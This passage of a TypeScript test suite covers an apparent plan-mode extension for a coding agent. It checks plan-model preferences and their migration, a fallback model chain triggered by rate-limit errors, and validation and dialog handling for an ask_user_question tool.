    writePrefs(JSON.stringify({ version: 3, planModel: "zai-anthropic/glm-5.3", planThinking: "high" }));
    const ext = createFakePi(["read"], { plan: true });
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    assert.ok(ext.modelSets.some((m: any) => m.provider === "zai-anthropic" && m.id === "glm-5.3"),
      "--plan start applies the plan model");

    const ext2 = createFakePi(["read"], {});
    const ctx2 = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext2.handlers.session_start?.[0]({ reason: "startup" }, ctx2);
    assert.equal(ext2.modelSets.length, 0, "normal start leaves the active model alone");
  });

  it("resume keeps the session model (no plan/global override)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({ version: 3, planModel: "zai-anthropic/glm-5.3" }));
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "resume" }, ctx);
    assert.equal(ext.modelSets.length, 0, "resume does not switch models");
  });

  it("legacy v2 preferences migrate to v3 (plan model + thinking kept, normal-mode prefs dropped)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "low" },
      perModel: { "test/model-1": { planThinking: "low", normalThinking: "low" } },
      planModel: "zai-anthropic/glm-5.3",
      normalModel: "opencode-go/deepseek-v4.1-flash",
    }));
    const ext = createFakePi(["read"], { plan: true });
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    assert.ok(ext.modelSets.some((m: any) => m.provider === "zai-anthropic"), "v2 plan model honored");

    await ext.commands["plan-model"].handler("test/model-1", ctx); // rewrite -> v3 on disk
    const saved = prefsOnDisk();
    assert.equal(saved.version, 3, "rewritten as v3");
    assert.equal(saved.normalModel, undefined, "normal-mode model dropped");
    assert.equal(saved.defaults, undefined, "v2 defaults dropped");
  });

  it("a plan model missing from the registry warns once, then retries silently (bounded)", async function () {
    this.timeout(8000);
    cleanPrefs();
    writePrefs(JSON.stringify({ version: 3, planModel: "ghost/model" }));
    const notices: string[] = [];
    const ext = createFakePi(["read"], {});
    const models = [{ provider: "opencode-go", id: "deepseek-v4.1-flash" }];
    const ctx = fakeCtx({
      model: { provider: "opencode-go", id: "deepseek-v4.1-flash" },
      modelRegistry: {
        getAvailable: () => models,
        refresh: async () => {},
        find: (p: string, i: string) => models.find((m) => m.provider === p && m.id === i),
      },
    });
    ctx.ui.notify = (m: string) => notices.push(m);
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await ext.commands["plan"].handler("", ctx); // enter plan mode -> ghost model missing
    const notLoaded = () => notices.filter((n) => /not loaded yet/.test(n)).length;
    assert.equal(notLoaded(), 1, "warns exactly once");
    assert.equal(ext.modelSets.length, 0);

    // Simulate the retry timer + router:models-loaded firing repeatedly.
    await new Promise((r) => setTimeout(r, 1700));
    ext.pi.events.emit("router:models-loaded", {});
    await new Promise((r) => setTimeout(r, 1700));
    ext.pi.events.emit("router:models-loaded", {});
    await new Promise((r) => setTimeout(r, 1700));
    assert.equal(notLoaded(), 1, "retries stay silent — no toast loop");
    assert.equal(ext.modelSets.length, 0);
  });

  it("session_tree to a non-plan branch restores the pre-plan model and thinking", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({ version: 3, planModel: "zai-anthropic/glm-5.3", planThinking: "high" }));
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.commands["plan"].handler("", ctx); // enter plan mode -> glm-5.3 + high
    ctx.model = { provider: "zai-anthropic", id: "glm-5.3" };
    ext.modelSets.length = 0;

    // Switch to a branch with no pi-plan entry (leaves plan mode implicitly).
    const branchCtx = modelCtx({ provider: "zai-anthropic", id: "glm-5.3" });
    await ext.handlers.session_tree?.[0]({}, branchCtx);

    const restored = ext.modelSets[ext.modelSets.length - 1];
    assert.ok(restored && restored.provider === "opencode-go", "pre-plan model restored on branch switch");
    assert.equal(ext.thinkingLevel, "medium", "pre-plan thinking restored on branch switch");
  });

  it("a corrupt settings.json is backed up before being replaced", async () => {
    cleanPrefs();
    writeFileSync(prefsPath(), "{ this is not json ");
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx); // loads defaults
    await ext.commands["plan-thinking"].handler("high", ctx); // triggers a save

    assert.ok(existsSync(`${prefsPath()}.corrupt`), "corrupt file backed up");
    assert.equal(readFileSync(`${prefsPath()}.corrupt`, "utf8"), "{ this is not json ", "original bytes retained");
    assert.equal(prefsOnDisk().planThinking, "high", "fresh settings written");
  });

  it("savePreferences removes its tmp file when the final rename fails", async () => {
    cleanPrefs();
    // Force the rename to throw twice: settings.json and its .corrupt backup
    // are both non-empty directories, so the corrupt-backup rename AND the
    // tmp→settings.json rename both fail (ENOTEMPTY) — driving savePreferences
    // into the unlink(tmp) cleanup path. Valid legacy prefs force the
    // migration path that calls savePreferences.
    const settingsDir = prefsPath();
    const corruptDir = `${settingsDir}.corrupt`;
    const legacy = legacyPrefsPath();
    rmSync(settingsDir, { recursive: true, force: true }); // cleanPrefs() recreated it as a file
    mkdirSync(path.join(settingsDir, "keep"), { recursive: true });
    writeFileSync(path.join(settingsDir, "keep", "f.txt"), "x");
    mkdirSync(path.join(corruptDir, "keep"), { recursive: true });
    writeFileSync(path.join(corruptDir, "keep", "f.txt"), "x");
    mkdirSync(path.dirname(legacy), { recursive: true });
    writeFileSync(legacy, JSON.stringify({ version: 3 }));

    try {
      const ext = createFakePi(["read"], {});
      const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
      await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx); // migration attempts the save

      const tmp = `${prefsPath()}.${process.pid}.tmp`;
      assert.ok(!existsSync(tmp), "tmp file cleaned up after failed rename");
    } finally {
      rmSync(settingsDir, { recursive: true, force: true });
      rmSync(corruptDir, { recursive: true, force: true });
    }
  });

  it("/plan-model without a ref opens the picker in the TUI", async () => {
    initTheme("dark");
    cleanPrefs();
    const ext = createFakePi(["read"], {});
    const ctx = modelCtx({ provider: "opencode-go", id: "deepseek-v4.1-flash" });
    ctx.mode = "tui";
    ctx.ui.custom = async (factory: any) => new Promise<any>((resolve) => {
      const done = (result: any) => resolve(result);
      const component = factory({ requestRender() {} }, {}, {}, done);
      setTimeout(() => component.handleInput("\r"), 0);
    });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await ext.commands["plan-model"].handler("", ctx);
    assert.ok(prefsOnDisk().planModel, "picker selection saved as the plan model");
  });
});


describe("fallback model chain", () => {
  function fallbackCtx(model: any): any {
    const models = [
      { provider: "test", id: "model-1" },
      { provider: "opencode-go", id: "deepseek-v4-flash" },
      { provider: "zai-coding-cn", id: "glm-5-turbo" },
    ];
    return fakeCtx({
      model,
      modelRegistry: {
        getAvailable: () => models,
        refresh: async () => {},
        find: (p: string, i: string) => models.find((m) => m.provider === p && m.id === i),
      },
    });
  }

  function overloadMsg(): any {
    return { role: "assistant", stopReason: "error", errorMessage: "429 Too Many Requests: rate limit exceeded" };
  }

  function successMsg(): any {
    return { role: "assistant", stopReason: "end_turn", errorMessage: undefined };
  }

  it("switches to the first fallback on overload", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["opencode-go/deepseek-v4-flash", "zai-coding-cn/glm-5-turbo"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "fix the bug" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    assert.ok(ext.modelSets.some((m: any) => m.provider === "opencode-go" && m.id === "deepseek-v4-flash"),
      "switches to first fallback on overload");
  });

  it("advances through the chain when each fallback also overloads (review: CRITICAL)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["opencode-go/deepseek-v4-flash", "zai-coding-cn/glm-5-turbo"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    // Overload on primary -> switch to fallback[0] (deepseek). Pi's own retry
    // loop continues the SAME turn against the new model (agent.continue — no
    // before_agent_start fires on retry continuations, verified in
    // agent-session.js: emitBeforeAgentStart is only in the prompt() path).
    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    // Overload on fallback[0] -> advance to fallback[1] (glm-5-turbo).
    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    assert.ok(ext.modelSets.some((m: any) => m.provider === "zai-coding-cn" && m.id === "glm-5-turbo"),
      "advances to fallback[1] after fallback[0] also overloads");
  });

  it("skips a fallback missing from the registry (review: MEDIUM)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["missing/model", "opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    assert.ok(ext.modelSets.some((m: any) => m.provider === "opencode-go" && m.id === "deepseek-v4-flash"),
      "missing model is skipped, next valid fallback is used");
  });

  it("restores the primary model on a successful message (review: HIGH)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    assert.equal(ext.modelSets.length, 1, "first overload switches once");

    // Success -> restores the primary model (test/model-1), not just resets
    // the index.
    await ext.handlers.message_end?.[0]({ message: successMsg() }, ctx);
    assert.ok(ext.modelSets.some((m: any) => m.provider === "test" && m.id === "model-1"),
      "success restores the primary model");
  });

  it("resets the chain on a successful message so the next overload switches again", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    assert.equal(ext.modelSets.length, 1, "first overload switches once");

    // Success -> reset. Next overload switches to fallback[0] again.
    await ext.handlers.message_end?.[0]({ message: successMsg() }, ctx);
    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    assert.equal(ext.modelSets.length, 3, "success reset the chain (restore + switch again)");
  });

  it("does not trigger on non-overload errors (e.g. context overflow)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({
      message: { role: "assistant", stopReason: "error", errorMessage: "context_length_exceeded" },
    }, ctx);
    assert.equal(ext.modelSets.length, 0, "context overflow does not trigger fallback");
  });

  it("does not fall back when no fallbackModels are configured", async () => {
    cleanPrefs();
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    assert.equal(ext.modelSets.length, 0, "no chain configured -> no switch");
  });

  it("restores the primary on the NEXT turn when a turn ended on a fallback (review: HIGH)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      normalModel: "test/model-1",
      fallbackModels: ["opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    // Emulate a host that emits model_select (source 'set') on setModel — the
    // applyingStoredModel guard in before_agent_start must suppress preference
    // writes (review: MEDIUM — regression risk across plan-mode transitions).
    const origSetModel = ext.pi.setModel.bind(ext.pi);
    ext.pi.setModel = async (m: any) => {
      const ok = await origSetModel(m);
      const ms = ext.handlers.model_select?.[0];
      if (ms) await ms({ model: m, previousModel: ctx.model, source: "set" }, ctx);
      return ok;
    };
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    // Overload -> on fallback, turn ends (no success message; retry budget gone).
    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    // Next fresh turn: before_agent_start MUST restore the primary, not strand us.
    await ext.handlers.before_agent_start?.[0]({ prompt: "next task" }, ctx);
    assert.ok(ext.modelSets.some((m: any) => m.provider === "test" && m.id === "model-1"),
      "before_agent_start restores the primary after a turn ended on a fallback");
    // The model_select emission during restore must NOT have overwritten the
    // persisted per-mode preference.
    const saved = JSON.parse(readFileSync(prefsPath(), "utf8"))["pi-plan"];
    assert.equal(saved.normalModel, "test/model-1", "restore did not corrupt normalModel");
  });

  it("does not corrupt per-mode model preferences on fallback switch (review: MEDIUM)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      normalModel: "test/model-1",
      fallbackModels: ["opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    // Emulate a host that emits model_select (source 'set') when setModel is
    // called — the applyingStoredModel guard must suppress preference writes.
    const origSetModel = ext.pi.setModel.bind(ext.pi);
    ext.pi.setModel = async (m: any) => {
      const ok = await origSetModel(m);
      const ms = ext.handlers.model_select?.[0];
      if (ms) await ms({ model: m, previousModel: ctx.model, source: "set" }, ctx);
      return ok;
    };
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx);
    const saved = JSON.parse(readFileSync(prefsPath(), "utf8"))["pi-plan"];
    assert.equal(saved.normalModel, "test/model-1", "per-mode pick not overwritten by fallback switch");
  });

  it("exhausts the chain without looping when all fallbacks overload (review: LOW)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx); // -> deepseek
    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx); // deepseek overloaded, no more fallbacks
    assert.equal(ext.modelSets.length, 1, "no further switches after chain exhausted");
    assert.equal(ext.modelSets.filter((m: any) => m.provider === "test").length, 0, "no fallback re-loop");
  });

  it("notifies and keeps the reference when the primary is not in the registry (review: MEDIUM)", async () => {
    cleanPrefs();
    writePrefs(JSON.stringify({
      version: 2,
      defaults: { planThinking: "high", normalThinking: "medium" },
      perModel: {},
      fallbackModels: ["opencode-go/deepseek-v4-flash"],
    }));
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "gone", id: "vanished" }); // primary NOT in registry
    const notices: string[] = [];
    ctx.ui.notify = (m: string) => notices.push(m);
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await ext.handlers.before_agent_start?.[0]({ prompt: "task" }, ctx);

    await ext.handlers.message_end?.[0]({ message: overloadMsg() }, ctx); // -> deepseek, primary=gone/vanished
    await ext.handlers.message_end?.[0]({ message: successMsg() }, ctx);   // restore fails: not in registry
    assert.ok(notices.some((n) => /Could not restore primary model gone\/vanished/.test(n)), "user warned");
  });

  it("/plan-fallback set/clear/view manage the chain", async () => {
    cleanPrefs();
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    const notices: string[] = [];
    ctx.ui.notify = (m: string) => notices.push(m);
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await ext.commands["plan-fallback"].handler("set opencode-go/deepseek-v4-flash zai-coding-cn/glm-5-turbo", ctx);
    assert.ok(notices.some((n) => /Fallback chain set: opencode-go\/deepseek-v4-flash → zai-coding-cn\/glm-5-turbo/.test(n)));

    await ext.commands["plan-fallback"].handler("", ctx);
    assert.ok(notices.some((n) => /fallback: opencode-go\/deepseek-v4-flash → zai-coding-cn\/glm-5-turbo/.test(n)), "view shows the chain");

    await ext.commands["plan-fallback"].handler("set invalid-ref", ctx);
    assert.ok(notices.some((n) => /Invalid model ref/.test(n)), "invalid ref rejected");

    await ext.commands["plan-fallback"].handler("clear", ctx);
    assert.ok(notices.some((n) => /cleared/.test(n)));
    await ext.commands["plan-fallback"].handler("", ctx);
    assert.ok(notices.some((n) => /No fallback models configured/.test(n)), "view after clear");
  });

  it("/plan-fallback set/clear roll back in-memory state when the save fails (0.16.5)", async () => {
    cleanPrefs();
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    const notices: string[] = [];
    ctx.ui.notify = (m: string) => notices.push(m);
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    // Seed a known chain on disk first.
    await ext.commands["plan-fallback"].handler("set test/model-1", ctx);

    // Force savePreferences to fail: make the settings dir unwritable
    // (the tmp→file rename then fails on POSIX).
    const agentDir = path.dirname(prefsPath());
    const mode = statSync(agentDir).mode;
    chmodSync(agentDir, 0o500);
    try {
      await ext.commands["plan-fallback"].handler("set opencode-go/deepseek-v4-flash", ctx);
      assert.ok(notices.some((n) => /Could not save fallback setting/.test(n)), "set reports the save failure");
      await ext.commands["plan-fallback"].handler("clear", ctx);
      assert.ok(notices.filter((n) => /Could not save fallback setting/.test(n)).length >= 2, "clear also reports the failure");
    } finally {
      chmodSync(agentDir, mode);
    }

    // Both handlers must have restored the pre-command chain in memory AND
    // on disk: view still shows the seeded chain, disk untouched.
    await ext.commands["plan-fallback"].handler("", ctx);
    assert.ok(notices.some((n) => /fallback: test\/model-1 \(idx 0\)/.test(n)), "in-memory chain restored to pre-command state");
    assert.deepEqual(JSON.parse(readFileSync(prefsPath(), "utf8"))["pi-plan"].fallbackModels, ["test/model-1"], "disk state restored");
  });

  it("/plan-execute with no written plan warns and never executes (0.16.5)", async () => {
    cleanPrefs();
    const ext = createFakePi(["read"], {});
    const ctx = fallbackCtx({ provider: "test", id: "model-1" });
    const notices: string[] = [];
    ctx.ui.notify = (m: string) => notices.push(m);
    let executed = false;
    ctx.sessionManager.newSession = () => { executed = true; };
    await ext.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    await ext.commands["plan-execute"].handler("new", ctx);
    await ext.commands["plan-execute"].handler("flow", ctx);
    assert.equal(notices.filter((n) => /No plan is ready for execution/.test(n)).length, 2, "both invocations warn");
    assert.equal(executed, false, "no session created without a plan");
  });
});

describe("ask_user_question validation", () => {
  it("schema requires 2-4 options and exposes recommended", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: true });
    const def = toolDefs.ask_user_question;
    assert.ok(def);
    assert.equal(def.parameters?.properties?.options?.minItems, 2);
    assert.equal(def.parameters?.properties?.options?.maxItems, 4);
    assert.ok(def.parameters?.properties?.recommended, "recommended field should exist");
  });

  it("uses the built-in select dialog in non-TUI (rpc) mode (no custom() dependency)", async () => {
    // ctx.ui.select works in RPC mode (sends an RPC dialog request the host can handle),
    // unlike ctx.ui.custom which is a no-op stub. The tool must use select, not custom.
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    let selectCalled = false;
    const ctx = fakeCtx({
      hasUI: true,
      mode: "rpc",
      ui: {
        ...fakeCtx().ui,
        custom: async () => { throw new Error("custom() must not be called"); },
        select: async (_q: string, opts: string[]) => { selectCalled = true; return opts[0]; },
      },
    });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    const res = await qd.execute("c1", { question: "Q?", options: [{ label: "A" }, { label: "B" }] }, undefined, undefined, ctx);
    assert.ok(selectCalled, "select dialog used in rpc mode");
    assert.equal(res.details?.answer, "A");
  });

  it("serializes concurrent ask_user_question calls (single modal dialog slot)", async () => {
    // Regression guard for the parallel-tool-calls hang: two ask_user_question
    // calls in one assistant turn must not race for the single ctx.ui.select
    // modal — the second dialog opens only after the first resolves, and both
    // return answers.
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    let inDialog = 0;
    let maxConcurrent = 0;
    const order: string[] = [];
    let resolveFirst!: (v: string) => void;
    const firstGate = new Promise<string>((r) => { resolveFirst = r; });
    ctx.ui.select = async (title: string) => {
      inDialog++;
      maxConcurrent = Math.max(maxConcurrent, inDialog);
      order.push(`enter:${title}`);
      if (title.includes("First")) {
        const answer = await firstGate; // hold the first dialog open
        inDialog--;
        order.push("exit:First");
        return answer;
      }
      inDialog--;
      order.push("exit:Second");
      return "Second answer";
    };

    const qd = toolDefs.ask_user_question;
    const p1 = qd.execute("c1", { question: "First?", options: [{ label: "A" }, { label: "B" }] }, undefined, undefined, ctx);
    const p2 = qd.execute("c2", { question: "Second?", options: [{ label: "C" }, { label: "D" }] }, undefined, undefined, ctx);

    // Give the queue a tick: only the first dialog may be open so far.
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(maxConcurrent, 1, "second select must not start before the first resolves");

    resolveFirst("A");
    const [r1, r2] = await Promise.all([p1, p2]);
    assert.equal(maxConcurrent, 1, "dialogs never overlapped");
    assert.equal(r1.details?.answer, "A");
    assert.equal(r2.details?.answer, "Second answer");
    assert.deepEqual(order, ["enter:First?", "exit:First", "enter:Second?", "exit:Second"]);
  });

  it("rejects blank label at execute", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    await assert.rejects(
      qd.execute("c1", { question: "Q?", options: [{ label: "" }, { label: "Option 2" }] }, undefined, undefined, ctx),
      /Each option must have a non-blank label\./,
    );
  });

  it("rejects duplicate labels at execute", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    await assert.rejects(
      qd.execute("c1", { question: "Q?", options: [{ label: "Duplicate" }, { label: "Duplicate" }] }, undefined, undefined, ctx),
      /Option labels must be unique\./,
    );
  });

  it("rejects 'Other' label at execute", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    await assert.rejects(
      qd.execute("c1", { question: "Q?", options: [{ label: "Other" }, { label: "Option B" }] }, undefined, undefined, ctx),
      /Option labels cannot conflict with the "Other" label\./,
    );
  });

  it("rejects label starting with 'Other ' at execute", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    await assert.rejects(
      qd.execute("c1", { question: "Q?", options: [{ label: "Other (specify)" }, { label: "Option B" }] }, undefined, undefined, ctx),
      /Option labels cannot conflict with the "Other" label\./,
    );
  });

  it("rejects 'other' (case-insensitive) label at execute", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    await assert.rejects(
      qd.execute("c1", { question: "Q?", options: [{ label: "other" }, { label: "Option B" }] }, undefined, undefined, ctx),
      /Option labels cannot conflict with the "Other" label\./,
    );
  });

  it("rejects recommended that does not match any option label", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    await assert.rejects(
      qd.execute("c1", { question: "Q?", options: [{ label: "A" }, { label: "B" }], recommended: "C" }, undefined, undefined, ctx),
      /recommended must match one of the option labels\./,
    );
  });

  it("accepts recommended matching an option (case-insensitive, trimmed)", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    // valid recommended → no throw, falls through to the no-UI fallback path
    const res = await qd.execute("c1", { question: "Q?", options: [{ label: "A" }, { label: "B" }], recommended: "  b " }, undefined, undefined, ctx);
    assert.ok(res);
    assert.match(res.content?.[0]?.text ?? "", /UI is not available/);
  });

  it("works in normal (non-plan) mode without guardPlanMode rejection", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: false });
    const ctx = fakeCtx({ hasUI: false });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    const qd = toolDefs.ask_user_question;
    assert.ok(qd);
    // Previously guardPlanMode threw in normal mode; now it must succeed (no-UI fallback).
    const res = await qd.execute("c1", { question: "Q?", options: [{ label: "A" }, { label: "B" }] }, undefined, undefined, ctx);
    assert.ok(res);
    assert.match(res.content?.[0]?.text ?? "", /UI is not available/);
  });

  it("deprecated ask_plan_question alias is no longer registered", async () => {
    const { handlers, toolDefs } = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true });
    await handlers.session_start?.[0]({ reason: "startup" }, ctx);

    assert.equal(toolDefs.ask_plan_question, undefined, "removed alias must stay removed");
  });
});

describe("ask_user_question interactive list flow", () => {
  // Uses the built-in ctx.ui.select dialog.
  // The recommended option is marked with ★; "Other / type my answer" opens a simple editor.

  async function runWithSelect(
    toolDefs: any,
    params: any,
    selectChoice: string | null,
    editorValue?: string,
  ): Promise<any> {
    const ctx = fakeCtx({
      hasUI: true,
      mode: "tui",
      ui: {
        ...fakeCtx().ui,
        select: async (_q: string, _o: string[]) => selectChoice,
        editor: async (_t: string, _d: string) => editorValue ?? "",
      },
    });
    return toolDefs.ask_user_question.execute("c1", params, undefined, undefined, ctx);
  }

  it("shows the built-in select with the recommended option ★-marked", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: false });
    let shownQuestion = "";
    let shownOptions: string[] = [];
    const ctx = fakeCtx({
      hasUI: true,
      mode: "tui",
      ui: {
        ...fakeCtx().ui,
        select: async (q: string, opts: string[]) => { shownQuestion = q; shownOptions = opts; return null; },
      },
    });
    await toolDefs.ask_user_question.execute("c1", {
      question: "Q?",
      options: [{ label: "A", description: "desc A" }, { label: "B" }],
      recommended: "B",
    }, undefined, undefined, ctx);
    assert.equal(shownQuestion, "Q?");
    assert.deepEqual(shownOptions, ["A — desc A", "★ B", "Other / type my answer"], "recommended B marked with ★, Other appended");
  });

  it("selecting an option returns the answer with 0-based selectedIndex", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: false });
    const res = await runWithSelect(toolDefs, {
      question: "Q?",
      options: [{ label: "A" }, { label: "B" }],
    }, "B");
    assert.equal(res.details?.answer, "B");
    assert.equal(res.details?.wasCustom, false);
    assert.equal(res.details?.selectedIndex, 1, "0-based index of B");
  });

  it("cancellation (select returns null) reports cancelled", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: false });
    const res = await runWithSelect(toolDefs, {
      question: "Q?",
      options: [{ label: "A" }, { label: "B" }],
    }, null);
    assert.equal(res.details?.cancelled, true);
    assert.equal(res.details?.answer, null);
  });

  it("Other / type my answer opens the editor and returns the custom text", async () => {
    const { toolDefs } = createFakePi(["read"], { plan: false });
    const res = await runWithSelect(toolDefs, {
      question: "Q?",
      options: [{ label: "A" }, { label: "B" }],
    }, "Other / type my answer", "my custom answer");
